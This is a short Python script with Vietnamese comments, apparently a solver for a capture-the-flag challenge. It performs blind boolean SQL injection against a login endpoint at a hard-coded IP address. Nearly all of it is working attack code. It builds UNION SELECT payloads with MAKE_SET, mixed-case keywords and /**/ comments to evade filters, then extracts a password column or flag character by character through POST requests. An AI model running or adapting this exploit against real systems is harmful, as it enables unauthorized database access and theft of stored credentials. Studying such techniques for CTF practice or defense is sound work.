import requests
import string

# --- CẤU HÌNH ---
URL = "http://50.116.19.213:3000/login"
CHARSET = string.ascii_letters + string.digits + "{}_-@!?."

# --- MỤC TIÊU ---
# Hãy thử "users" / "password" trước.
# Nếu ra rác (MD5) hoặc không chạy, đổi thành "flag" / "flag"
TABLE_NAME = "users"
COLUMN_NAME = "password"

# Query con: Dùng comment /**/ chèn vào giữa các hàm để tránh bị xóa
# LiMiT/**/0,1 -> Lấy dòng 1. LiMiT/**/1,1 -> Lấy dòng 2
TARGET_QUERY = f"SeLeCt/**/{COLUMN_NAME}/**/FrOm/**/{TABLE_NAME}/**/LiMiT/**/0,1"

def solve():
    print(f"--- BẮT ĐẦU DUMP (Kỹ thuật MAKE_SET + Comment Bypass) ---")
    print(f"Target: {TABLE_NAME}.{COLUMN_NAME}")
    
    flag = ""
    
    for i in range(1, 100):
        found = False
        for char in CHARSET:
            char_code = ord(char)
            
            # --- LOGIC MỚI ---
            # Dùng comment /**/ để chia cắt hàm: AsCiI/**/(...)
            # Make_Set(1, "admin") -> Trả về "admin"
            # Make_Set(0, "admin") -> Trả về ""
            
            # Condition: asCiI(miD(query, i, 1)) = char_code
            # Chèn /**/ vào giữa tên hàm và dấu ngoặc
            condition = f'(AsCiI/**/(MiD/**/(({TARGET_QUERY}),{i},1))={char_code})'
            
            # Payload Make_Set
            func = f'MaKe_SeT/**/({condition},"admin")'
            
            # Nhân bản 6 cột
            payload = f'"/**/UnIoN/**/SeLeCt/**/{",".join([func]*6)}#'
            
            try:
                r = requests.post(URL, data={'username': payload, 'password': '123'}, timeout=5)
                
                # Logic: Make_Set(1) -> "admin" -> Uhuuu -> True
                # Logic: Make_Set(0) -> "" -> No user -> False
                if "no user" not in r.text.lower():
                    flag += char
                    print(f"\r[+] Found: {flag}", end="", flush=True)
                    found = True
                    break
            except:
                pass
        
        if not found:
            print(f"\n[DONE] Kết quả: {flag}")
            break

if __name__ == "__main__":
    solve()